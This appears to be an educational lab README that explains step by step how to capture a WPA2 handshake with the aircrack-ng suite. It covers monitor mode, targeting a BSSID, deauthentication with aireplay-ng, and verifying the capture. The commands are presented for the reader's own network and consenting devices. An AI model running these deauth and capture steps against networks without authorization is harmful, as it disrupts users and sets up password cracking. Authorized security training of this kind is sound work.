# WPA2 Handshake Lab Guide

> **Legal & Ethical Disclaimer**
>
> This repository and the documented procedures are for **educational and authorized security testing purposes only**.
>
> - **Authorization:** Never use these tools or techniques on any network, device, or infrastructure without explicit, written permission from the owner.
> - **Legality:** Unauthorized access to a computer network is a federal crime under the Computer Fraud and Abuse Act (CFAA) in the United States and under similar laws globally.
> - **Liability:** The author of this repository assumes no liability for any misuse of this information. You are 100% responsible for your own actions.
> - **Best Practices:** Always conduct wireless audits in a controlled laboratory environment using hardware you own.

## 1. Prepare the VM

VMware is the software used in this lab. Select the appropriate options if you choose to use another hypervisor.

- Open the Kali Linux VM settings and find the **Network Adapter** tab. Set your network connection to **NAT** or **Host-Only**. This was the setting used when the lab was conducted. (It controls the VM's own virtual networking only. The USB Wi-Fi adapter is passed through directly, so this setting does not affect the capture.)
- Next, select **USB Controller** and set USB compatibility to **USB 2.0** or **3.1**. If your adapter cannot communicate with the VM, try another USB version and retry.

> **Hardware note:** Your USB Wi-Fi adapter must support both **monitor mode** and **packet injection**. Not all adapters do, so check your chipset before starting.

## 2. Boot Up Kali Linux

- Let Kali load fully, then plug in your Wi-Fi adapter.
- You should see a VMware pop-up: **New USB Device Detected**. Choose **Connect to a virtual machine**, select your Kali VM, and hit **OK**. If no pop-up appears, look for a USB icon at the bottom-right of the VMware window, left-click it, and select **Connect (disconnect from host)**.
- Log in to Kali, open a terminal, and confirm the adapter is connected:

```bash
iwconfig
```

Look for `wlan0` in the list. Yours may be named differently. If so, find the interface with `IEEE 802.11` beside it and note its name.

## 3. Switch to Monitor Mode

- Background services such as NetworkManager and wpa_supplicant can interfere with monitor mode, pulling the interface back to managed mode or forcing channel changes mid-capture. Stop them first. This drops your normal Wi-Fi connection, which is expected in the lab:

```bash
sudo airmon-ng check kill
```

- Start monitor mode on your interface:

```bash
sudo airmon-ng start [YOUR INTERFACE]
```

- Run `iwconfig` again and confirm **Mode** is set to **Monitor**. Your interface may now be appended with `mon` (for example, `wlan0mon`). Use the new name from here on.

```text
wlan0mon  IEEE 802.11  Mode:Monitor  Tx-Power=9 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on
```

## 4. Using airodump-ng

- Note the MAC address of your router.
- Begin monitoring:

```bash
sudo airodump-ng [YOUR INTERFACE]
```

- Watch the rightmost column (**ESSID**) for your network name. Once you find it, press `Ctrl+C` to stop. Confirm it is the right network by comparing the **BSSID** (leftmost column) to your router's MAC:

```text
Router label MAC:     F8:32:2E:2C:D4:3A
airodump-ng Listing:  FA:32:2E:2C:D4:3A
```

> **Why these don't match:** The BSSID airodump-ng shows may not match the MAC printed on your router. Many routers broadcast several SSIDs (main, guest, separate 2.4 and 5 GHz) and derive a distinct BSSID for each from the radio's base MAC, often by setting the locally-administered bit (which turns `F8` into `FA`) or incrementing the last byte. The sticker MAC is frequently a different interface entirely, such as the LAN or WAN port. airodump-ng is reporting the real BSSID from the beacon frame. Use the one it shows for your network, since that is the correct one to target.

- Take note of the MAC from the listing, then narrow monitoring to just your network:

```bash
sudo airodump-ng --bssid [MAC FROM LISTING] [YOUR INTERFACE]
```

Example:

```bash
sudo airodump-ng --bssid FA:32:2E:2C:D4:3A wlan0mon
```

- The **CH** column shows the channel your network is on. Note it now, since you will need it in the next step. You are now monitoring your network.

## 5. Deauthentication

- Select the MAC address of a device you have consent to use that is connected to the network. You can get it from the device's own settings, or by identifying it under the **STATION** column while monitoring. Take note of this MAC.

> **MAC randomization:** Modern phones and laptops often use a randomized (private) MAC per network, so the STATION entry may not match the address on the device's label. Identify your device by the private or Wi-Fi address it reports for *this specific network*, or disconnect and reconnect it and watch which STATION appears.

- Press `Ctrl+C` to stop monitoring.
- Open a **second terminal** and send a single deauthentication packet to that device:

```bash
sudo aireplay-ng --deauth 1 -a [MAC FROM LISTING] -c [MAC OF PARTICIPATING DEVICE] [YOUR INTERFACE]
```

- Confirm the channel. aireplay-ng prints the channel it finds the AP on, which should match the **CH** value you noted in Step 4:

```text
Waiting for beacon frame (BSSID: FA:32:2E:2C:D4:3A) on channel 10
```

Here, channel 10 is in use.

- Return to your **first terminal** and relaunch monitoring, this time locked to that channel and logging to a file:

```bash
sudo airodump-ng --bssid [MAC FROM LISTING] -c [CHANNEL NUMBER] -w [PATH FOR LOG FILES] [YOUR INTERFACE]
```

Example:

```bash
sudo airodump-ng --bssid FA:32:2E:2C:D4:3A -c 10 -w /home/kali/Desktop/capture wlan0mon
```

This creates five files by default (here, on the Desktop, named `capture`) and locks monitoring to the single channel instead of channel-hopping.

- Watch the top line. An empty space to the right of the data is where the handshake notice will appear:

```text
CH 10 ][ Elapsed: 2 mins ][ 2026-02-26 18:45
```

- Return to your **second terminal** and send a few directed deauth packets:

```bash
sudo aireplay-ng --deauth 5 -a [MAC FROM LISTING] -c [MAC OF PARTICIPATING DEVICE] [YOUR INTERFACE]
```

You may see an error like `wlan0mon is on channel 10, but the AP uses channel 6`. That means the channel switched. Return to the first terminal, stop monitoring (`Ctrl+C`), and re-run it with the new channel number. Success looks like:

```text
Sending 64 directed DeAuth (code 7). STMAC: [MAC OF PARTICIPATING DEVICE]
```

- Quickly return to the first terminal and watch that empty spot for:

```text
WPA handshake: [MAC FROM LISTING]
```

- If it does not appear, rerun the deauth. If it keeps failing, try a different device you have permission to use.
- Once you see it, press `Ctrl+C` in both terminals to stop the monitoring and the deauth.

## 6. Verify the Handshake

The airodump-ng notice is a good sign, but confirm the capture file actually contains a complete handshake:

```bash
aircrack-ng [PATH]/capture-01.cap
```

It should list your network with `(1 handshake)` next to the BSSID. You can also open the `.cap` in Wireshark and filter for `eapol`. A complete 4-way handshake shows four EAPOL messages (M1 through M4).

**You have successfully captured and verified a WPA handshake.**
